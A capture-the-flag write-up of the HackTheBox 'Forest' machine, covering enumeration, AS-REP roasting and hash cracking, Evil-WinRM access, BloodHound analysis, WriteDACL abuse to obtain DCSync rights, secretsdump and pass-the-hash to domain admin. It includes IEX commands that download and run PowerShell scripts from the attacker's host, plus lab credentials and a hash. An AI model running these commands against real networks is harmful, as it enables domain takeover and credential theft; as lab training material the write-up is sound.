---
title: "Forest HackTheBox Writeup: RPC Enumeration and AS-REP Roasting"
description: >-
  Forest HackTheBox Easy Windows machine writeup covering AXFR - Domain Zone
  Transfer Attack (Failed), RPC Enumeration - Getting valid domain users,
  Performing an AS-RepRoast attack with the obtained us
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - windows
  - easy
  - forest
  - axfr-domain-zone-transfer-attack-failed
  - rpc-enumeration-getting-valid-domain-users
  - cracking-hashes
  - abusing-winrm-evilwinrm
  - ldap-enumeration-ldapdomaindump
  - bloodhound-enumeration
  - penetration-testing
  - privilege-escalation
---

# Forest

{% embed url="https://app.hackthebox.com/machines/212" %}

{% hint style="warning" %}
**Skills:**

* AXFR - Domain Zone Transfer Attack (Failed)
* RPC Enumeration - Getting valid domain users
* Performing an AS-RepRoast attack with the obtained users
* Cracking Hashes
* Abusing WinRM - EvilWinRM
* LDAP Enumeration - ldapdomaindump
* BloodHound Enumeration
* Gathering system information with SharpHound.ps1 - PuckieStyle
* Representing and visualizing data in BloodHound
* Finding an attack vector in BloodHound
* Abusing Account Operators Group - Creating a new user
* Abusing Account Operators Group - Assigning a group to the newly created user
* Abusing WriteDacl in the domain - Granting DCSync Privileges
* DCSync Exploitation - Secretsdump.py
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (1559).png" alt=""><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (1560).png" alt=""><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.10.10.161 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (1561).png" alt=""><figcaption></figcaption></figure>

**Analysis of open ports with extractport:**/ Using the extractport function to in a concise format display open ports and copy them to the clipboard.

<figure><img src="../../../.gitbook/assets/image (1562).png" alt=""><figcaption></figcaption></figure>

**Port Version Scan with Nmap :**/ Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p88,135,139,389,445,464,593,636,3268,3269,5985,9389,47001,49664,49665,49666,49671,49676,49677,49682,49705,49914 10.10.10.161 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (1563).png" alt=""><figcaption></figcaption></figure>

## **List and operation:** <a href="#enumeration-et-exploitation" id="enumeration-et-exploitation"></a>

### **SMB Reconnaissance:** <a href="#reconnaissance-smb" id="reconnaissance-smb"></a>

Using CrackMapExec to identify the operating system

```bash
crackmapexec cmb 10.10.10.161
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1564).png" alt=""><figcaption></figcaption></figure></div>

To resolve domain names to IP addresses via DNS, the domain name associated with its IP address/ is inserted into the `/etc/hosts` file.

<figure><img src="../../../.gitbook/assets/image (1566).png" alt=""><figcaption></figcaption></figure>

/_/Exploration of SMB shares on the network to identify shared resources but no results. //_

```bash
crackmapexec smb 10.10.10.161 --shares
```

```bash
smbclient -L 10.10.10.161 -N
```

<figure><img src="../../../.gitbook/assets/image (1565).png" alt=""><figcaption></figcaption></figure>

### **RPC Reconnaissance:** <a href="#reconnaissance-rpc" id="reconnaissance-rpc"></a>

Use of rpcclient to interact with CPP services and collect resource information

```bash
rpccclient -U "" 10.10.10.161 -N
enumdomusers
```

<figure><img src="../../../.gitbook/assets/image (1567).png" alt=""><figcaption></figcaption></figure>

#### List the groups:

```bash
rpcclient -U "" 10.10.10.161 -N -c 'enumdomgroups'
```

<figure><img src="../../../.gitbook/assets/image (1569).png" alt=""><figcaption></figcaption></figure>

## ASREPRoast attack:

#### With a list of valid users, we will conduct an AS-RepRoast attack as we do not need user passwords.

We will use `grep` to filter user names, then insert these data into a file

```bash
rpcclient -U "" 10.10.10.161 -N -c 'enumdomusers' | grep -oP '/[.*?/]' | grep -v 0x | tr -d '[]' > users
```

<figure><img src="../../../.gitbook/assets/image (1568).png" alt=""><figcaption></figcaption></figure>

#### We use the GetNPUsers.py tool to extract user information without a password:

```bash
GetNPUsers.py htb.local/ -no-pass -usersfile users
```

<figure><img src="../../../.gitbook/assets/image (1570).png" alt=""><figcaption></figcaption></figure>

#### We retrieve the hash of the user's password "lucinda" and try to break it with John the Ripper using a predefined password list:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

<figure><img src="../../../.gitbook/assets/image (1571).png" alt=""><figcaption></figcaption></figure>

#### We use CrackMapExec to check if the cracked password is correct by attempting a WinRM connection:

```bash
crackmapexec winrm 10.10.10.161 -u 'svc-alfresco' -p 's3rvice'
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1573).png" alt=""><figcaption></figcaption></figure></div>

#### Finally, we use Evil-WinRM to connect to the remote machine with cracked identification information:

```bash
evil-winrm -i 10.10.10.161 -u 'svc-alfresco' -p 's3rvice'
```

<figure><img src="../../../.gitbook/assets/image (1574).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation:

### Domain Enumeration with BloodHound <a href="#domain-enumeration-with-bloodhound" id="domain-enumeration-with-bloodhound"></a>

<details>

<summary>Installation Bloodhound:</summary>

```
apt install neo4j bloodhound
neo4j console &> /dev/null & disown
lsof -i:7474
```

/_/Log in to Bloodhound with the names neo4j:neo4j. //_

![](https://hacking-notes-jordan.gitbook.io/~gitbook/image?url=https:%2F%2F3892280740-files.gitbook.io%2F%7E%2Ffiles%2Fv0%2Fb%2Fgitbook-x-prod.appspot.com%2Fo%2Fspaces%252FOeqybfPyWliD6m1hbKa3%252Fuploads%252F5FZcDczkNZW0GsV9GveF%252Fimage.png%3Falt=media%26token=5de0c395-08b3-4abc-b373-683dddae7528/\&width=300/\&dpr=4/\&quality=100/\&sign=24bf837c04919e72ec25399b5eb63e0e4c1ea9abe1362606119b2c5ac4d8fd74)

**Launching BloodHound.**

```bash
bloodhound &> /dev/null & disown
```

</details>

<figure><img src="../../../.gitbook/assets/image (1577).png" alt=""><figcaption></figcaption></figure>

### Collect Information with SharpHound.ps1 <a href="#collect-information-with-sharphound.ps1" id="collect-information-with-sharphound.ps1"></a>

{% embed url="https://github.com/puckiestyle/powershell/blob/master/SharpHound.ps1" %}

### Transfer the collected data to a Linux server.

```bash
python3 -m http.server 80
```

```bash
IEX(New-object Net.WebClient).downloadString('http://10.10.14.8/SharpHound.ps1')
```

<figure><img src="../../../.gitbook/assets/image (2121).png" alt=""><figcaption></figcaption></figure>

```bash
Invoke-BloodHound -CollectionMethod All
```

<figure><img src="../../../.gitbook/assets/image (2122).png" alt=""><figcaption></figcaption></figure>

#### We transfer the zip file to our team.

```bash
download C:/Users/svc-alfresco/Desktop/bh/20240329121547_BloodHound.zip data.zip
```

<figure><img src="../../../.gitbook/assets/image (2123).png" alt=""><figcaption></figcaption></figure>

/_/Import zip file in Bloodhound. //_

<figure><img src="../../../.gitbook/assets/image (1555).png" alt=""><figcaption></figcaption></figure>

### BloodHound Analysis and Operations <a href="#analyse-et-exploitation" id="analyse-et-exploitation"></a>

#### Filtering data to find the shortest path to the domain administrator.

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1556).png" alt=""><figcaption></figcaption></figure></div>

#### Identification of membership in a potentially problematic group (Account Operator).

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1557).png" alt=""><figcaption></figcaption></figure></div>

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1558).png" alt=""><figcaption></figcaption></figure></div>

#### Using user creation capability to prepare a DCSync attack.

```bash
net user jordanmacia password123$ /add /domain
```

<figure><img src="../../../.gitbook/assets/image (2125).png" alt=""><figcaption></figcaption></figure>

### DCSync Attempt without Sufficient Rights

```bash
impacket-secretsdump htb.local/jordanmacia@10.10.10.161
```

<figure><img src="../../../.gitbook/assets/image (2127).png" alt=""><figcaption></figcaption></figure>

#### Added user to a group with higher permissions (`Exchange Windows Permissions`).

<figure><img src="../../../.gitbook/assets/image (2128).png" alt=""><figcaption></figcaption></figure>

```bash
net group "Exchange Windows Permissions" jordanmacia /add
```

<figure><img src="../../../.gitbook/assets/image (2130).png" alt=""><figcaption></figcaption></figure>

### Attaque WriteDACL:

<figure><img src="../../../.gitbook/assets/image (2131).png" alt=""><figcaption></figcaption></figure>

```bash
$SecPassword = ConvertTo-SecureString 'password123$' -AsPlainText -Force
$Cred = New-Object System.Management.Automation.PSCredential('htb.local/jordanmacia', $SecPassword)
```

Preparing WriteDACL attack using PowerView.ps1 to add functionality.

{% embed url="https://github.com/PowerShellMafia/PowerSploit/blob/dev/Recon/PowerView.ps1" %}

<figure><img src="../../../.gitbook/assets/image (2132).png" alt=""><figcaption></figcaption></figure>

#### Transfer File

```
python3 -m http.server 80
```

```bash
powershell "IEX(New-Object Net.WebClient).downloadString('http://10.10.14.11/PowerView.ps1')"
```

## DCSync Attack Vulnerability <a href="#dcsync-attack-vulnerability" id="dcsync-attack-vulnerability"></a>

#### Run the Add-DomainObjectAcl command to get the hashes.

```
Add-DomainObjectAcl -Credential $Cred -TargetIdentity "DC=htb,DC=local" -PrincipalIdentity jordanmacia -Rights DCSync
```

#### Using Impacket to extract hashes with the user jordanmacia.

```
impacket-secretsdump htb.local/jordanmacia@10.10.10.161
```

<figure><img src="../../../.gitbook/assets/image (2133).png" alt=""><figcaption></figcaption></figure>

### Pass-the-Hash Attack:

Using the administrator's NT hash for Pass-the-Hash attack.

```bash
evil-winrm -i 10.10.10.161 -u 'Administrator' -H '32693b11e6aa90eb43d32c72a07ceea6'
```

#### Access to the system with administrator rights.

<figure><img src="../../../.gitbook/assets/image (2134).png" alt=""><figcaption></figcaption></figure>

### Final Flag :)

<figure><img src="../../../.gitbook/assets/image (2135).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1413).png" alt="" width="563"><figcaption></figcaption></figure>
